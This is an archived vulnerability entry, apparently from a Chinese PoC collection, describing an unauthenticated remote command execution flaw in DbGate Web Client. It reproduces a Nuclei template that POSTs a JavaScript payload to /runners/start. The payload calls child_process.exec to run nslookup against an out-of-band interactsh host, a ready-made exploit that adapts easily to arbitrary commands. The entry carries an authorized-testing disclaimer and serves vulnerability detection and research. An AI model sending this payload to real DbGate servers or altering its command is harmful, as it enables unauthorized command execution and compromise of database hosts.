---
title: 'dbgate-unauth-rce: DbGate Web Client - Unauthenticated Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: DbGate Web Client
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dbgate-unauth-rce.yaml
biupoc_url: https://poc.biu.life/ti/GoMBwp3Zg3iIszwines1qPvuKFA6WlL2SPOFDGu_xSTCGEiBwEPY9usj8OHPM3FaXE0iFTDrlfHLH5mmGcRaTQsKeTaP5WtFeJ1RfWGLbHuyKdEZ5xiBXsvvm0fCHLo
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/dbgate_unauth_rce/
- https://s4e.io/tools/dbgate-web-client-unauth-rce-vulnerability-detection-scanner
- https://github.com/dbgate/dbgate/security
---

# dbgate-unauth-rce: DbGate Web Client - Unauthenticated Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GoMBwp3Zg3iIszwines1qPvuKFA6WlL2SPOFDGu_xSTCGEiBwEPY9usj8OHPM3FaXE0iFTDrlfHLH5mmGcRaTQsKeTaP5WtFeJ1RfWGLbHuyKdEZ5xiBXsvvm0fCHLo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：DbGate Web Client
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

DbGate Web Client Management is suspectible to an unauthenticated remote code execution vulnerability.

## PoC

```yaml
id: dbgate-unauth-rce

info:
  name: DbGate Web Client - Unauthenticated Remote Command Execution
  author: h0j3n
  severity: critical
  description: |
    DbGate Web Client Management is suspectible to an unauthenticated remote code execution vulnerability.
  reference:
    - https://github.com/dbgate/dbgate
    - https://dbgate.org/docs/env-variables.html
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H
    cvss-score: 9.8
    cwe-id: CWE-78,CWE-94
  metadata:
    max-request: 1
    shodan-query: http.favicon.hash:1198579728
  tags: http,rce,oast,electron,dbgate,oss,vuln

http:
  - raw:
      - |
        POST /runners/start HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"script":"process.mainModule.require('child_process').exec('nslookup {{interactsh-url}}')"}

    matchers:
      - type: dsl
        dsl:
          - status_code == 200
          - contains(body, '\"runid\"')
          - contains(interactsh_protocol, "dns")
        condition: and
# digest: 4a0a00473045022100836c39eedc7ce49c8a78c7f4023783d1e7894a264313573b24ca97f8001f4bfe02204c315a8638383d687d76a6a6cbaa6a00025b9557d79c7cbd06645ffbca23148d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dbgate-unauth-rce-dbgate-web-client-unauthenticated-remote-command-execution.yaml`](../../pocs/2025/2025_dbgate-unauth-rce-dbgate-web-client-unauthenticated-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dbgate-unauth-rce.yaml
- https://docs.escape.tech/documentation/platform/vulnerabilities/dbgate_unauth_rce/
- https://s4e.io/tools/dbgate-web-client-unauth-rce-vulnerability-detection-scanner
- https://github.com/dbgate/dbgate/security
